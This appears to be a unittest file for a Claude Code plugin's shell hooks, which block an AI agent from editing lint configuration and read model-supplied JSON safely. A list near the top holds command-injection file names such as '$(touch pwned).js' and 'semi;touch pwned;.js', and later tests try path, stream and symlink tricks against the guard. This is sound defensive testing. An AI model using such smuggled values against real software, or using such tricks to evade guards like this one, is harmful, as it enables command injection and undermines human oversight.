"""The plugin's hooks, each run for real the way Claude Code runs it: `sh <script>` with the hook input as
JSON on stdin. Run: python3 -I -m unittest discover -s tests

Every run here has a PATH that holds a shell, awk and a few POSIX tools and nothing else, so python3, node,
jq and the package managers are hidden from the hook: a hook that needed one would fail these tests. The
inputs are hostile on purpose. A file path or a command in a hook's input came from a model, which may have
taken it from an issue, so a name with a space, a quote, a newline, $( ), a backtick or a leading dash has
to stay a name. Where the computer has more than one shell or awk (dash, bash, ksh, busybox; gawk, mawk),
the main cases run under each pair."""
import json, os, pathlib, random, re, shutil, subprocess, tempfile, time, unittest

from layout import CORE, EXTRAS, ROOT as REPO, locate, script as find_script  # noqa: E402

TESTS = pathlib.Path(__file__).resolve().parent
# The core plugin's hook scripts; `find_script(name)` finds any script in either plugin.
SCRIPTS = CORE / "scripts"
REPO_ROOT = REPO
HOOKS_JSON = CORE / "hooks" / "hooks.json"

FORBIDDEN = ("python3", "python", "node", "jq", "npm", "npx", "pnpm", "yarn", "bun")
TOOLS = ("cat", "tr", "cut", "date", "mkdir", "ls", "sort", "tail", "git")
OVERRIDE = "BHT_ALLOW_LINT_CONFIG=1"
WHY = "gent fixes the code, not the rule"
LINT_CONFIGS = ["eslint.config.js", "eslint.config.mjs", ".eslintrc", ".eslintrc.json", ".eslintignore", "stylelint.config.cjs",
                ".stylelintrc", ".stylelintrc.yml", ".stylelintignore", "prettier.config.js", ".prettierrc", ".prettierrc.toml",
                ".prettierignore", "biome.json", "biome.jsonc", ".editorconfig", "lint-staged.config.mjs", ".lintstagedrc",
                ".lintstagedrc.json"]
# Names a file can really have. Each must reach the lint command as one argument and start nothing.
HOSTILE_NAMES = ["a b.js", "it's.js", 'say "hi".js', "new\nline.js", "tab\there.js", "$(touch pwned).js", "`touch pwned`.js",
                 "-rf.js", "--config=evil.js", "semi;touch pwned;.js", "pipe|touch pwned.js", "amp&touch pwned&.js", "star*.js",
                 "q?.js", "[a].js", "{file}.js", "%s%n.js", "back\\slash.js", "dollar$HOME.js", "$1.js", "uni-\u00e9-\U0001f600.js",
                 "trailing space .js", " lead.js", "ends-with-newline\n", "#hash.js", "~tilde.js", "!bang.js", "'", '"',
                 "a'b\"c$(touch pwned)`touch pwned`\n;x.js"]

WORK = None
WORLDS = []
# The first PATH folder of each awk: what reads the input is awk, whichever shell started it.
AWKS = []


def _probe_reftable():
    folder = tempfile.mkdtemp(prefix="bht-probe-")
    try:
        return subprocess.run(["git", "init", "-q", "--ref-format=reftable", folder], capture_output=True).returncode == 0
    finally:
        shutil.rmtree(folder, ignore_errors=True)


def _probe_case_insensitive():
    folder = tempfile.mkdtemp(prefix="bht-probe-")
    try:
        open(os.path.join(folder, "Probe"), "w").close()
        return os.path.exists(os.path.join(folder, "probe"))
    finally:
        shutil.rmtree(folder, ignore_errors=True)


# Whether this git can keep refs in reftable (2.46 or later) and whether this disk ignores letter case: some tests build states that need one.
REFTABLE = _probe_reftable()
CASE_INSENSITIVE = _probe_case_insensitive()


def setUpModule():
    """One PATH folder per shell and awk pair on this computer. Each holds links named sh and awk and the
    few POSIX tools the hooks use, so that is all a hook can find."""
    global WORK
    WORK = tempfile.mkdtemp(prefix="bht-hooks-")
    shells = {name: shutil.which(name) for name in ("sh", "dash", "bash", "ksh", "busybox") if shutil.which(name)}
    awks = {name: shutil.which(name) for name in ("awk", "gawk", "mawk", "original-awk", "busybox") if shutil.which(name)}
    seen = set()
    for shell_name, shell in shells.items():
        for awk_name, awk in awks.items():
            key = (os.path.realpath(shell), os.path.realpath(awk))
            # The default pair (sh, awk) always comes first; another name for the same pair adds nothing.
            if key in seen:
                continue
            seen.add(key)
            WORLDS.append((f"{shell_name}+{awk_name}", make_bin(f"{shell_name}-{awk_name}", shell, awk)))
            if key[1] not in {os.path.realpath(os.path.join(folder, "awk")) for _name, folder in AWKS}:
                AWKS.append(WORLDS[-1])


def tearDownModule():
    shutil.rmtree(WORK, ignore_errors=True)


def make_bin(name, shell, awk, drop=(), extra=None):
    folder = os.path.join(WORK, "bin-" + name)
    os.makedirs(folder)
    links = {"sh": shell, "awk": awk, **{tool: shutil.which(tool) for tool in TOOLS}}
    for link, target in links.items():
        if link not in drop and target:
            os.symlink(target, os.path.join(folder, link))
    for link, body in (extra or {}).items():
        path = os.path.join(folder, link)
        pathlib.Path(path).write_text(body)
        os.chmod(path, 0o755)
    return folder


def default_bin():
    return WORLDS[0][1]


def run(script, payload=None, *, raw=None, project=None, env=None, bin_dir=None, cwd=None, scripts=SCRIPTS, args=()):
    """Run one hook script as Claude Code does. `payload` is the hook input; `raw` sends bytes as they are."""
    bin_dir = bin_dir or default_bin()
    data = raw if raw is not None else json.dumps(payload)
    if isinstance(data, str):
        data = data.encode()
    home = os.path.join(WORK, "home")
    os.makedirs(home, exist_ok=True)
    full_env = {"PATH": bin_dir, "HOME": home, "CI": "1"}
    if project is not None:
        full_env["CLAUDE_PROJECT_DIR"] = str(project)
    full_env.update(env or {})
    started = time.monotonic()
    result = subprocess.run([os.path.join(bin_dir, "sh"), str(pathlib.Path(scripts) / script), *args], input=data, capture_output=True,
                            env=full_env, cwd=cwd or WORK, timeout=120)
    result.seconds = time.monotonic() - started
    result.out = result.stdout.decode("utf-8", "replace")
    result.err = result.stderr.decode("utf-8", "replace")
    return result


def event(tool, tool_input, name="PreToolUse", cwd="/somewhere/else", **more):
    return {"session_id": "s1", "transcript_path": "/t/s1.jsonl", "cwd": cwd, "permission_mode": "default", "hook_event_name": name,
            "tool_name": tool, "tool_input": tool_input, "tool_use_id": "toolu_01", **more}


def edit(path, **more):
    return event("Edit", {"file_path": str(path), "old_string": "a", "new_string": "b"}, **more)


class Repo:
    """A folder that is a repo set up for the team (it has .claude/bht-profile.json), or one that is not."""

    def __init__(self, test, profile=None, name="repo"):
        self.base = tempfile.mkdtemp(prefix="bht-", dir=WORK)
        test.addCleanup(shutil.rmtree, self.base, ignore_errors=True)
        self.root = pathlib.Path(self.base, name)
        (self.root / "src").mkdir(parents=True)
        if profile is not None:
            self.write_profile(profile)

    def write_profile(self, profile):
        (self.root / ".claude").mkdir(exist_ok=True)
        text = profile if isinstance(profile, str) else json.dumps(profile, indent=2)
        (self.root / ".claude" / "bht-profile.json").write_text(text)

    def git(self, *args):
        """Run the real git in the repo, with no user config, so a test can commit the profile."""
        env = {**os.environ, "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_SYSTEM": os.devnull, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "noreply@example.com",
               "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "noreply@example.com"}
        for name in [n for n in env if n.startswith("GIT_") and n.endswith(("_DIR", "_FILE", "_TREE"))]:
            del env[name]
        subprocess.run(["git", "-C", str(self.root), *args], check=True, capture_output=True, env=env)

    def git_out(self, *args):
        env = {**os.environ, "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_SYSTEM": os.devnull, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "noreply@example.com",
               "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "noreply@example.com"}
        return subprocess.run(["git", "-C", str(self.root), *args], check=True, capture_output=True, text=True, env=env).stdout.strip()

    def commit_profile(self):
        """Make the profile what the lint hook trusts: committed, and the profile on the base branch as fetched
        (refs/remotes/origin/main, with origin/HEAD pointing at it), the way a clone has it. No remote is added."""
        self.git("init", "-q")
        self.git("add", "-f", ".claude/bht-profile.json")
        self.git("commit", "-q", "-m", "profile")
        self.set_base()

    def set_base(self, branch="main", to="HEAD", head=True):
        """Record origin/<branch> at a commit, and (by default) origin/HEAD as pointing at it."""
        self.git("update-ref", f"refs/remotes/origin/{branch}", to)
        if head:
            self.git("symbolic-ref", "refs/remotes/origin/HEAD", f"refs/remotes/origin/{branch}")

    def file(self, rel, text="x\n"):
        path = self.root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)
        return path

    def pwned(self):
        """Every file named pwned under the repo's folder, or in the folder the hooks run in."""
        found = [os.path.join(at, name) for at, _dirs, names in os.walk(self.base) for name in names if name == "pwned"]
        return found + [p for p in [os.path.join(WORK, "pwned")] if os.path.exists(p)]


class HookCase(unittest.TestCase):
    def assertSilent(self, result, msg=None):
        self.assertEqual((result.returncode, result.out, result.err), (0, "", ""), msg)

    def assertBlocked(self, result, msg=None):
        self.assertEqual(result.returncode, 2, msg or result.err)
        self.assertEqual(result.out, "", msg)
        self.assertIn(WHY, result.err, msg)
        self.assertIn(OVERRIDE, result.err, msg)

    def assertOneLine(self, result, hook, msg=None):
        """The hook broke, logged one line and let the action through."""
        self.assertEqual((result.returncode, result.out), (0, ""), msg or result.err)
        self.assertEqual(len(result.err.splitlines()), 1, result.err)
        self.assertTrue(result.err.startswith(f"bht-team hook {hook}: "), result.err)


class Wiring(HookCase):
    """hooks/hooks.json: a valid file in the shape Claude Code reads, each hook a script that needs no local tool."""

    def setUp(self):
        self.config = json.loads(HOOKS_JSON.read_text())
        self.entries = [(name, group, hook) for name, groups in self.config["hooks"].items() for group in groups for hook in group["hooks"]]

    def scripts(self):
        return [re.fullmatch(r'sh "\$\{CLAUDE_PLUGIN_ROOT\}/scripts/([\w.-]+\.sh)"', hook["command"]).group(1) for _e, _g, hook in self.entries]

    def test_the_file_has_the_shape_claude_code_reads(self):
        self.assertEqual(sorted(self.config), ["description", "hooks"])
        self.assertIsInstance(self.config["description"], str)
        self.assertEqual(sorted(self.config["hooks"]), ["PostToolUse", "PreToolUse", "SessionStart"])
        for name, group, hook in self.entries:
            self.assertEqual(sorted(group), ["hooks", "matcher"], name)
            # Only letters and "|": Claude Code then compares each name exactly, with no pattern. The subagent
            # guard is the one exception: it also watches the GitHub tools of any MCP server, by a pattern.
            self.assertRegex(group["matcher"], r"^[A-Za-z]+(\|[A-Za-z]+)*$|^Bash\|Edit\|Write\|MultiEdit\|NotebookEdit\|mcp__\.\*\(.+\)\.\*$", name)
            self.assertLessEqual(set(hook), {"type", "command", "timeout", "statusMessage"}, name)
            self.assertEqual(hook["type"], "command")
            self.assertIsInstance(hook["timeout"], int)
            # The shell form, with the placeholder inside double quotes so a folder with a space stays one word.
            self.assertRegex(hook["command"], r'^sh "\$\{CLAUDE_PLUGIN_ROOT\}/scripts/[\w.-]+\.sh"$')
        self.assertEqual([g["matcher"] for g in self.config["hooks"]["SessionStart"]], ["startup"])
        self.assertEqual([g["matcher"] for g in self.config["hooks"]["PreToolUse"]], ["Edit|Write|MultiEdit", "Bash|Edit|Write|MultiEdit|NotebookEdit|mcp__.*([Gg][Ii][Tt][Hh][Uu][Bb]|[Bb][Hh][Tt]-[Cc][Ll][Ii]).*"])
        self.assertEqual([g["matcher"] for g in self.config["hooks"]["PostToolUse"]], ["Edit|Write|MultiEdit", "Bash"])

    def test_each_hook_is_a_posix_script_that_is_there_and_has_a_test(self):
        tested = {"welcome-once.sh": Welcome, "guard-lint-config.sh": Guard, "guard-subagent-posts.sh": SubagentGuard, "lint-on-write.sh": Lint,
                  "filter-test-output.sh": TrimTestOutput}
        self.assertEqual(sorted(self.scripts()), sorted(tested))
        for script, case in tested.items():
            self.assertTrue(any(name.startswith("test_") for name in dir(case)), script)
            path = find_script(script)
            self.assertTrue(path.is_file(), script)
            self.assertTrue(os.access(path, os.X_OK), script)
            self.assertEqual(path.read_text().splitlines()[0], "#!/bin/sh", script)

    def test_no_shipped_hook_calls_a_tool_the_session_may_not_have(self):
        for script in self.scripts() + ["_hook-lib.sh", "run-hook.sh"]:
            code = "\n".join(line for line in (find_script(script)).read_text().splitlines() if not line.lstrip().startswith("#"))
            # The two lists of command names the test-log hook matches against are text, not calls.
            code = code.replace("(grep|rg|tail|head|sed|awk|python)", "").replace("(pnpm|npm|yarn|npx|bun|turbo)", "")
            # The guard's match list of interpreter names is data it compares a subagent's command against, not a program the hook runs:
            # that one line is left out of the scan, and only that line (a test below holds that no other line of any hook names one).
            code = re.sub(r'split\("python python2 python3 node nodejs deno bun ruby perl php", P, " "\)  # INTERP: names the guard matches against', "", code)
            for word in ("python", "jq", "npx", "npm", "pnpm", "node", "eval", "bash", "curl"):
                self.assertNotRegex(code, rf"(^|[^\w.-]){word}($|[^\w.-])", f"{script} uses {word}")
        # The one place that looks for node only widens PATH for the repo's own lint command.
        self.assertIn("command -v node", (find_script("_node-path.sh")).read_text())

    def test_the_one_allowed_list_of_interpreter_names_is_a_match_list_and_no_hook_runs_one(self):
        guard = find_script("guard-subagent-posts.sh").read_text()
        line = [l for l in guard.splitlines() if "# INTERP: names the guard matches against" in l]
        self.assertEqual(len(line), 1)
        # It is only ever split into the INTERP table, which is read with `in` and never run.
        self.assertRegex(line[0], r'^\s*n = split\("[a-z0-9 ]+", P, " "\)  # INTERP')
        self.assertIn("for (i = 1; i <= n; i++) INTERP[P[i]] = 1", guard)
        rest = guard.replace(line[0], "")
        for script in self.scripts() + ["_hook-lib.sh", "run-hook.sh"]:
            text = rest if script == "guard-subagent-posts.sh" else find_script(script).read_text()
            code = "\n".join(l for l in text.splitlines() if not l.lstrip().startswith("#"))
            code = code.replace("(grep|rg|tail|head|sed|awk|python)", "")
            for word in ("python", "python3", "node", "ruby", "perl", "deno", "bun", "php"):
                self.assertNotRegex(code, rf"(^|[\s;|&(`$]){word}\s", f"{script} runs {word}")

    def test_the_update_notice_is_not_a_core_hook(self):
        # It needs python3 and the network, so it is unhooked here; its files wait for the extras plugin.
        self.assertNotIn("update-notice", HOOKS_JSON.read_text())
        self.assertIn("make no network call", self.config["description"])
        for name in ("update-notice.sh", "update-notice.py"):
            self.assertTrue((find_script(name)).is_file(), name)

    def test_the_path_folder_of_these_tests_hides_the_forbidden_tools(self):
        for name, folder in WORLDS:
            for tool in FORBIDDEN:
                self.assertIsNone(shutil.which(tool, path=folder), f"{name}: {tool}")


class Reader(HookCase):
    """_hook-lib.sh: the JSON reader and the path helper every hook stands on, held against Python's own."""
    GET = '. "$1"; BHT_INPUT=$(cat); bht_json_get "$2"; status=$?; printf "%s" "$BHT_VALUE"; exit "$status"'
    NORMALIZE = '. "$1"; bht_normalize "$2"; status=$?; printf "%s" "$BHT_PATH"; exit "$status"'
    WORDS = ["file_path", "tool_input", "cwd", "a.b", "tool_input.file_path", "", "k", "\u00e9", 'q"', "b\\", "new\nline", "x y"]
    PIECES = ["a", "/", ".", "..", " ", "\n", "\t", "\r", '"', "\\", "'", "$(x)", "`x`", "{", "}", "[", "]", ":", ",", "\u00e9", "\U0001f600", "\x1b", "\x7f", "\\n", '\\"',
              "file_path", "\\u0041", "%s", "*", "-", "\x08", "\x0c", "\x01", "\x02", "\x1d"]

    def shell(self, script, *args, raw=b"", bin_dir=None):
        bin_dir = bin_dir or default_bin()
        return subprocess.run([os.path.join(bin_dir, "sh"), "-c", script, "sh", str(find_script("_hook-lib.sh")), *args], input=raw, capture_output=True, env={"PATH": bin_dir}, timeout=60)

    def text(self, rng):
        return "".join(rng.choice(self.PIECES) for _ in range(rng.randint(0, 12)))

    def value(self, rng, depth=0):
        kind = rng.randint(0, 9 if depth < 4 else 5)
        if kind <= 2:
            return self.text(rng)
        if kind == 3:
            return rng.choice([True, False, None])
        if kind == 4:
            return rng.choice([0, -1, 3.5, 1e21, -2.5e-7, 12345678901234567890])
        if kind == 5:
            return rng.choice([{}, [], "", "/"])
        if kind <= 7:
            return [self.value(rng, depth + 1) for _ in range(rng.randint(0, 4))]
        return {rng.choice(self.WORDS + [self.text(rng)]): self.value(rng, depth + 1) for _ in range(rng.randint(0, 5))}

    def test_it_reads_the_string_a_json_parser_reads(self):
        rng = random.Random(28)
        seen = {0: 0, 3: 0, 5: 0}
        for round_ in range(260):
            doc = self.value(rng, 3) if round_ % 9 == 0 else {rng.choice(self.WORDS): self.value(rng, 1) for _ in range(rng.randint(0, 4))}
            if round_ % 3 and isinstance(doc, dict):
                doc["tool_input"] = self.value(rng, 2) if round_ % 5 == 0 else {**{w: self.value(rng, 2) for w in rng.sample(self.WORDS, 3)}, "file_path": self.value(rng, 3 if round_ % 4 else 0)}
            text = json.dumps(doc, ensure_ascii=bool(round_ % 2), indent=rng.choice([None, None, 1, "\t"]), separators=rng.choice([None, (",", ":"), (" , ", " : ")]))
            inner = doc.get("tool_input") if isinstance(doc, dict) else None
            found = inner.get("file_path", self) if isinstance(inner, dict) else self
            want = (3, b"") if found is self else (5, b"") if not isinstance(found, str) or "\0" in found else (0, found.encode())
            for name, folder in AWKS:
                got = self.shell(self.GET, "tool_input.file_path", raw=text.encode(), bin_dir=folder)
                self.assertEqual((got.returncode, got.stdout), want, f"{name}: {text}")
            seen[want[0]] += 1
        self.assertTrue(all(count > 20 for count in seen.values()), seen)

    def test_a_path_is_normalized_the_way_a_path_library_does_it(self):
        rng = random.Random(29)
        parts = ["a", "b c", ".", "..", "", "..", ".", "x\ny", "...", ".hidden", "-dash", "$(x)", "é", " "]
        for _ in range(150):
            path = "/" + "/".join(rng.choice(parts) for _ in range(rng.randint(0, 9))) + rng.choice(["", "/", "\n", "/."])
            want = "/" + os.path.normpath("/" + path).lstrip("/")
            for name, folder in AWKS:
                got = self.shell(self.NORMALIZE, path, bin_dir=folder)
                self.assertEqual((got.returncode, got.stdout.decode()), (0, want), f"{name}: {path!r}")
        for relative in ["", "a/b", "./a", "~/a", "C:\\a"]:
            self.assertEqual(self.shell(self.NORMALIZE, relative).returncode, 3, relative)


class Guard(HookCase):
    """guard-lint-config.sh: in a set-up repo an edit to lint or formatter configuration is blocked."""

    def test_every_lint_and_formatter_config_is_blocked_with_the_reason_and_the_override(self):
        repo = Repo(self, {"version": 2})
        for name in LINT_CONFIGS:
            for tool in ("Edit", "Write", "MultiEdit"):
                r = run("guard-lint-config.sh", event(tool, {"file_path": str(repo.root / "packages" / "ui" / name), "content": "x"}), project=repo.root)
                self.assertBlocked(r, f"{tool} {name}")
                self.assertIn("lint or formatter configuration", r.err)
                self.assertEqual(len(r.err.splitlines()), 1)

    def test_other_files_pass_without_a_word(self):
        repo = Repo(self, {"version": 2})
        for name in ["src/index.ts", "eslint.config", "my.eslintrc", "myeslint.config.js", "docs/prettierrc.md",
                     "package.json", "src/", "biome.json.d/", "src/biome.json/..", ".claude/settings.json", "src/.claude/bht-profile.json.d/"]:
            self.assertSilent(run("guard-lint-config.sh", edit(f"{repo.root}/{name}"), project=repo.root), name)

    def test_a_package_json_edit_that_names_a_lint_config_key_is_blocked(self):
        repo, plain = Repo(self, {"version": 2}), Repo(self)
        path = repo.root / "package.json"
        configs = ['"eslintConfig": {"rules": {}}', '"eslintConfig":{"extends":"x"}', '"prettier": {"semi": false}', '"prettier":"./cfg.js"',
                   '"prettier": "@acme/prettier-config"', '"lint-staged": {"*.js": "eslint"}', '"stylelint": {"rules": {}}',
                   '"husky": {"hooks": {}}', '"simple-git-hooks": {"pre-commit": "x"}', '"lint-staged": ["a"]']
        for tool, field in (("Edit", "new_string"), ("Edit", "old_string"), ("Write", "content"), ("MultiEdit", "edits")):
            for config in configs:
                tool_input = {"file_path": str(path), field: [{"old_string": "a", "new_string": config}] if field == "edits" else config}
                self.assertBlocked(run("guard-lint-config.sh", event(tool, tool_input), project=repo.root), f"{tool} {field} {config}")
        self.assertBlocked(run("guard-lint-config.sh", event("Write", {"file_path": str(path), "content": '{\n  "name": "x",\n  "eslintConfig": {\n  }\n}'}),
                               project=repo.root))
        # Not in a set-up folder, but the repo the file sits in is one.
        self.assertBlocked(run("guard-lint-config.sh", event("Edit", {"file_path": str(path), "new_string": configs[0]}), project=plain.root))
        # Dependencies, scripts and other keys of package.json stay editable, and a repo with no profile is left alone.
        for text in ['"prettier": "^3.2.0"', '"lint-staged": "^15.0.0"', '"husky": "~9.0.0"', '"stylelint": "16.1.0"', '"eslint": "^9"',
                     '"scripts": {"lint": "eslint ."}', '"name": "prettier-demo"', '"devDependencies": {"prettier": "^3", "husky": "^9"}']:
            tool_input = {"file_path": str(path), "old_string": "a", "new_string": text}
            self.assertSilent(run("guard-lint-config.sh", event("Edit", tool_input), project=repo.root), text)
        self.assertSilent(run("guard-lint-config.sh", event("Edit", {"file_path": str(plain.root / "package.json"), "new_string": configs[0]}),
                              project=plain.root))

    def test_anything_under_husky_is_blocked(self):
        repo, plain = Repo(self, {"version": 2}), Repo(self)
        for rel in [".husky/pre-commit", ".husky/_/husky.sh", "packages/app/.husky/commit-msg", ".HUSKY/pre-push", ".husky//pre-commit",
                    "src/../.husky/pre-commit", ".husky\\pre-commit"]:
            self.assertBlocked(run("guard-lint-config.sh", edit(f"{repo.root}/{rel}"), project=repo.root), rel)
        self.assertSilent(run("guard-lint-config.sh", edit(f"{plain.root}/.husky/pre-commit"), project=plain.root))
        for rel in ["husky/pre-commit", "src/.huskyrc.md", "docs/husky.md"]:
            self.assertSilent(run("guard-lint-config.sh", edit(f"{repo.root}/{rel}"), project=repo.root), rel)

    def test_the_windows_trailing_dot_and_stream_tricks_name_the_same_file(self):
        repo = Repo(self, {"version": 2})
        root = str(repo.root)
        for path in [f"{root}/eslint.config.js\\.", f"{root}/eslint.config.js.", f"{root}/eslint.config.js...", f"{root}/eslint.config.js. ",
                     f"{root}/eslint.config.js\\", f"{root}/.prettierrc\\.\\.", f"{root}/.eslintrc.json:stream", f"{root}/.eslintrc::$DATA",
                     "C:\\work\\app\\eslint.config.js\\.", "C:\\work\\app\\biome.json.", f"{root}/.husky/pre-commit.", f"{root}/.husky\\pre-commit"]:
            self.assertBlocked(run("guard-lint-config.sh", edit(path), project=repo.root), path)
        for path in [f"{root}/src/a.ts.", f"{root}/notes.", f"{root}/myeslint.config.js."]:
            self.assertSilent(run("guard-lint-config.sh", edit(path), project=repo.root), path)

    def test_a_symlink_to_a_lint_config_is_that_config(self):
        repo, plain = Repo(self, {"version": 2}), Repo(self)
        config = repo.file("configs/eslint.config.js")
        notes = repo.file("notes.md")
        (repo.root / "docs").mkdir()
        os.symlink(config, repo.root / "docs" / "innocent.txt")
        os.symlink("../configs/eslint.config.js", repo.root / "docs" / "relative.txt")
        os.symlink(repo.root / "docs" / "innocent.txt", repo.root / "chain.txt")
        os.symlink(repo.root / "configs", repo.root / "folder-link")
        os.symlink("loop-b", repo.root / "loop-a")
        os.symlink("loop-a", repo.root / "loop-b")
        os.symlink(notes, repo.root / "eslint.config.mjs")
        for rel in ["docs/innocent.txt", "docs/relative.txt", "chain.txt", "folder-link/eslint.config.js", "docs/../docs/innocent.txt"]:
            self.assertBlocked(run("guard-lint-config.sh", edit(f"{repo.root}/{rel}"), project=repo.root), rel)
        # A link outside the repo that points at a config inside it, with the session started elsewhere.
        outside = pathlib.Path(plain.base, "outside.txt")
        os.symlink(config, outside)
        self.assertBlocked(run("guard-lint-config.sh", edit(outside), project=plain.root))
        # The name alone still decides, whatever the link points at; a loop is judged as typed and does not hang.
        self.assertBlocked(run("guard-lint-config.sh", edit(f"{repo.root}/eslint.config.mjs"), project=repo.root))
        self.assertSilent(run("guard-lint-config.sh", edit(f"{repo.root}/loop-a"), project=repo.root))
        # A link to an ordinary file is an ordinary file, and a repo with no profile is left alone.
        other = repo.file("other.md")
        os.symlink(other, repo.root / "docs" / "to-other.txt")
        self.assertSilent(run("guard-lint-config.sh", edit(f"{repo.root}/docs/to-other.txt"), project=repo.root))
        # The file a lint config name points at is that config, whichever name it is edited by.
        self.assertBlocked(run("guard-lint-config.sh", edit(notes), project=repo.root))
        plain_config = plain.file("eslint.config.js")
        os.symlink(plain_config, plain.root / "link.txt")
        self.assertSilent(run("guard-lint-config.sh", edit(f"{plain.root}/link.txt"), project=plain.root))

    PACKAGE = json.dumps({
        "name": "app", "scripts": {"prepare": "husky", "husky": "husky", "prettier": "prettier --check ."},
        "eslintConfig": {"extends": "x"}, "prettier": "@acme/prettier-config", "husky": {"hooks": {"pre-commit": "x"}},
        "lint-staged": {"*.js": "eslint --fix"}, "devDependencies": {"eslint": "^9.0.0"}}, indent=2)

    def package(self, repo, text=None):
        return repo.file("package.json", self.PACKAGE if text is None else text)

    def guard(self, repo, tool, tool_input):
        return run("guard-lint-config.sh", event(tool, tool_input), project=repo.root)

    def test_package_json_edits_are_judged_by_the_lines_they_change_not_by_what_the_file_holds(self):
        repo = Repo(self, {"version": 2})
        path = self.package(repo)
        text = self.PACKAGE
        # Writes of the whole file: judged against the file on disk.
        added = text.replace('"eslint": "^9.0.0"', '"eslint": "^9.0.0",\n    "vitest": "^2.0.0"')
        bumped = text.replace("^9.0.0", "^9.1.0")
        with_prettier = text.replace('"eslint": "^9.0.0"', '"eslint": "^9.0.0",\n    "prettier": "^3.2.0",\n    "husky": "^9.0.0",\n    "lint-staged": "~15.0.0"')
        for content in (added, bumped, with_prettier, text):
            self.assertSilent(self.guard(repo, "Write", {"file_path": str(path), "content": content}), content[-120:])
        # An Edit that holds lint-staged and prettier only as unchanged context.
        old = '  "lint-staged": {\n    "*.js": "eslint --fix"\n  },\n  "devDependencies": {\n    "eslint": "^9.0.0"'
        new = old + ',\n    "vitest": "^2.0.0"'
        self.assertSilent(self.guard(repo, "Edit", {"file_path": str(path), "old_string": old, "new_string": new}))
        old_prettier = '"prettier": "@acme/prettier-config",\n  "husky": {"hooks": {"pre-commit": "x"}}'
        self.assertSilent(self.guard(repo, "Edit", {"file_path": str(path), "old_string": old_prettier + ",", "new_string": old_prettier + ',\n  "private": true,'}) )
        for old, new in (('"eslint": "^9.0.0"', '"eslint": "^9.1.0"'), ('"eslint": "^9.0.0"', '"eslint": "^9.0.0", "prettier": "^3"'),
                         ('"eslint": "^9.0.0"', '"eslint": "^9.0.0", "husky": "^9", "lint-staged": "^15"'), ('"prepare": "husky"', '"prepare": "husky install"'),
                         ('"husky": "husky"', '"husky": "husky init"'), ('"prettier": "prettier --check ."', '"prettier": "prettier --write ."')):
            self.assertSilent(self.guard(repo, "Edit", {"file_path": str(path), "old_string": old, "new_string": new}), new)
        self.assertSilent(self.guard(repo, "MultiEdit", {"file_path": str(path), "edits": [
            {"old_string": '"eslint": "^9.0.0"', "new_string": '"eslint": "^9.1.0"'}, {"old_string": '"name": "app"', "new_string": '"name": "app2"'}]}))

    def test_package_json_edits_that_change_lint_config_are_blocked(self):
        repo = Repo(self, {"version": 2})
        path = self.package(repo)
        text = self.PACKAGE
        for content in (text.replace('"*.js": "eslint --fix"', '"*.js": "true"'), text.replace('"extends": "x"', '"extends": "y"'),
                        text.replace('"@acme/prettier-config"', '"other-config"'), text.replace('"pre-commit": "x"', '"pre-commit": "y"'),
                        json.dumps({"eslintConfig": {}}), text.replace('"lint-staged": {', '"lint-staged": {"a": "b", ')):
            self.assertBlocked(self.guard(repo, "Write", {"file_path": str(path), "content": content}), content[:80])
        # A Write that creates package.json with lint config, and one when the file cannot be read.
        fresh = Repo(self, {"version": 2})
        self.assertBlocked(self.guard(fresh, "Write", {"file_path": str(fresh.root / "package.json"), "content": self.PACKAGE}))
        # An edit inside a lint key that never names the key: judged by where the changed line sits on disk.
        for old, new in (('"*.js": "eslint --fix"', '"*.js": "true"'), ('"extends": "x"', '"extends": "y"'), ('"pre-commit": "x"', '"pre-commit": "y"'),
                         ('"extends": "x"', '"extends": "x",\n    "root": true')):
            self.assertBlocked(self.guard(repo, "Edit", {"file_path": str(path), "old_string": old, "new_string": new}), new)
        # An insertion between two unchanged lines of a lint key.
        self.assertBlocked(self.guard(repo, "Edit", {"file_path": str(path), "old_string": '"eslintConfig": {\n    "extends": "x"\n  }',
                                                     "new_string": '"eslintConfig": {\n    "extends": "x"\n  }'.replace('"x"', '"x",\n    "rules": {}')}))
        # One bad pair among good ones in a MultiEdit.
        self.assertBlocked(self.guard(repo, "MultiEdit", {"file_path": str(path), "edits": [
            {"old_string": '"name": "app"', "new_string": '"name": "app2"'}, {"old_string": '"*.js": "eslint --fix"', "new_string": '"*.js": "true"'}]}))
        # Edits that do not pair up are judged as wholly changed.
        self.assertBlocked(self.guard(repo, "MultiEdit", {"file_path": str(path), "edits": [{"old_string": "a"}, {"old_string": '"lint-staged": {', "new_string": "x"}]}))

    def big_package(self, repo, deps, bump=False):
        data = {"name": "big", "lint-staged": {"*.js": "eslint --fix"},
                "dependencies": {f"dep-{i:05d}": ("^2.0.0" if bump else "^1.0.0") for i in range(deps)}}
        return json.dumps(data, indent=2)

    def test_a_large_package_json_write_is_judged_in_a_few_seconds_and_never_by_the_timeout(self):
        repo = Repo(self, {"version": 2})
        path = repo.file("package.json", self.big_package(repo, 2000))
        # 2000 changed dependency lines: allowed.
        started = time.monotonic()
        r = self.guard(repo, "Write", {"file_path": str(path), "content": self.big_package(repo, 2000, bump=True)})
        self.assertSilent(r)
        self.assertLess(time.monotonic() - started, 5)
        # The same, plus one change inside lint-staged: blocked.
        changed = self.big_package(repo, 2000, bump=True).replace('"*.js": "eslint --fix"', '"*.js": "true"')
        started = time.monotonic()
        r = self.guard(repo, "Write", {"file_path": str(path), "content": changed})
        self.assertBlocked(r)
        self.assertLess(time.monotonic() - started, 5)
        # The same through one MultiEdit of 1000 pairs, and an Edit that changes every dependency at once.
        edits = [{"old_string": f'"dep-{i:05d}": "^1.0.0"', "new_string": f'"dep-{i:05d}": "^3.0.0"'} for i in range(1000)]
        started = time.monotonic()
        self.assertSilent(self.guard(repo, "MultiEdit", {"file_path": str(path), "edits": edits}))
        self.assertLess(time.monotonic() - started, 5)
        edits.append({"old_string": '"*.js": "eslint --fix"', "new_string": '"*.js": "true"'})
        self.assertBlocked(self.guard(repo, "MultiEdit", {"file_path": str(path), "edits": edits}))

    def test_an_edit_too_large_to_judge_is_blocked_with_its_own_reason_not_left_to_the_timeout(self):
        repo, plain = Repo(self, {"version": 2}), Repo(self)
        huge = self.big_package(repo, 12000)
        path = repo.file("package.json", huge)
